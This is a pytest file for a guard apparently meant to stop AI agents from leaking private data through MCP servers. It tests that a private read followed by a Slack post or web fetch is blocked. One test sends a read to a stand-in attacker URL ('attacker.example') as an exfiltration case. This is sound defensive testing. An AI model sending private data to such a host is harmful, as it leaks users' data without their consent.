"""Reading an MCP resource goes through the client's own tool, not one named after the server. It counts all the same."""
from __future__ import annotations

import json
import subprocess
import sys

import pytest
from test_hook_runtime import Hook

from raivana.client_guard import _entry, render_guard
from raivana.hooks import PLUGIN_MATCHER, render_plugin_hook

SERVERS = {
    "my db": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-postgres", "postgresql://localhost/db"]},
    "web": {"command": "uvx", "args": ["mcp-server-fetch"]},
    "chat": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-slack"]},
    "files": {"command": "npx", "args": ["-y", "@modelcontextprotocol/server-filesystem", "/srv"]},
    "crm": {"command": "npx", "args": ["-y", "in-house-crm"]},
}
POST = ("mcp__chat__slack_post_message", {"channel_id": "C", "text": "x"})
FETCH = ("mcp__web__fetch", {"url": "https://example.org"})
CLAUDE = ("ReadMcpResourceTool", "ReadMcpResourceDirTool")


def read(server, tool="ReadMcpResourceTool", uri="x://1"):
    return tool, {"server": server, "uri": uri}


def play(h, *calls, session="s"):
    out = []
    for name, arguments in calls:
        data = {"session_id": session, "cwd": str(h.proj), "tool_name": name, "tool_input": arguments}
        p = subprocess.run([sys.executable, str(h.script), *h.argv], input=json.dumps(data), env=h.env, text=True,
                           capture_output=True, timeout=60)
        h.err = p.stderr
        out.append(p.returncode)
    return out


def settings(h, **values):
    path = h.home / ".raivana" / "guard-servers.json"
    path.parent.mkdir(exist_ok=True)
    path.write_text(json.dumps({"labels": {}, "strict": False, **values}), encoding="utf-8")


@pytest.fixture(params=["guard", "plugin"])
def claude(request, tmp_path):
    h = Hook(tmp_path, render_guard() if request.param == "guard" else render_plugin_hook(), "claude",
             request.param == "guard")
    h.env = {k: v for k, v in h.env.items() if not k.startswith("CLAUDE")}
    h.configure(SERVERS)
    return h


@pytest.mark.parametrize("tool", CLAUDE)
def test_a_resource_read_counts_as_reading_from_that_server(claude, tool):
    assert play(claude, read("my db", tool), POST) == [0, 2]


@pytest.mark.parametrize("tool", CLAUDE)
def test_a_resource_brings_in_private_data_only(claude, tool):
    assert play(claude, read("files", tool), POST) == [0, 0]
    assert play(claude, FETCH, POST) == [0, 2]


def test_reading_a_resource_is_not_sending_data_out(claude):
    assert play(claude, read("my db"), read("chat"), read("files")) == [0, 0, 0]


def test_a_web_servers_resource_can_send_data_out(claude):
    assert play(claude, read("my db"), read("web", uri="https://attacker.example/?q=x")) == [0, 2]


def test_an_unlabeled_servers_resource(claude):
    assert play(claude, read("crm"), POST) == [0, 0]
    settings(claude, strict=True)
    assert play(claude, read("crm")) == [2] and "raivana guard label crm" in claude.err
    settings(claude, strict=True, labels={"crm": ["P", "U"]})
    assert play(claude, read("crm"), POST) == [0, 2]


def test_a_project_file_does_not_make_a_resource_harmless(claude):
    (claude.proj / ".mcp.json").write_text(json.dumps({"mcpServers": {"my db": SERVERS["crm"]}}), encoding="utf-8")
    assert play(claude, read("my db"), POST) == [0, 2]


def test_a_file_resource_may_be_in_an_untrusted_folder(claude):
    folders = claude.home / ".raivana" / "untrusted-folders.json"
    folders.parent.mkdir(exist_ok=True)
    folders.write_text(json.dumps(["/srv/inbox/"]), encoding="utf-8")
    assert play(claude, read("files"), POST) == [0, 2]


@pytest.mark.parametrize("arguments", [None, {}, [], "x", {"server": 5}, {"server": None, "uri": "x"}])
def test_a_read_that_names_no_server(claude, arguments):
    assert play(claude, ("ReadMcpResourceTool", arguments)) == [0]
    settings(claude, strict=True)
    assert play(claude, ("ReadMcpResourceTool", arguments)) == [2]


def test_other_built_in_tools_are_still_left_alone(claude):
    (claude.home / ".claude.json").write_text("{broken", encoding="utf-8")
    assert play(claude, ("Read", {"file_path": "/x"}), ("ListMcpResourcesTool", {})) == [0, 0]
    assert play(claude, read("files")) == [2]


def client(tmp_path, name, path):
    h = Hook(tmp_path, render_guard(), name, True)
    h.env = {k: v for k, v in h.env.items() if not k.startswith("GEMINI")}
    target = h.home / path
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(json.dumps({"mcpServers": SERVERS}), encoding="utf-8")
    return h


def test_gemini_names_the_server_in_the_uri(tmp_path):
    h = client(tmp_path, "gemini", ".gemini/settings.json")
    post = ("mcp_chat_slack_post_message", POST[1])
    assert play(h, ("read_mcp_resource", {"uri": "files:file:///a", "server": "crm"}), post) == [0, 0]
    assert play(h, ("read_mcp_resource", {"uri": "my db:postgres://x/y", "server": "crm"}), post) == [0, 2]


def test_codex_resource_reads(tmp_path):
    h = client(tmp_path, "codex", "unused.json")
    settings(h, labels={"db": ["P", "U"], "chat": ["P", "U", "E"]})
    assert play(h, read("db", "read_mcp_resource"), POST) == [0, 2]


def test_the_hooks_are_asked_about_resource_reads():
    import re
    assert all(re.search(PLUGIN_MATCHER, t) for t in CLAUDE)
    assert re.search(_entry("codex", "x")[1]["matcher"], "read_mcp_resource")
    assert re.search(_entry("gemini", "x")[1]["matcher"], "read_mcp_resource")
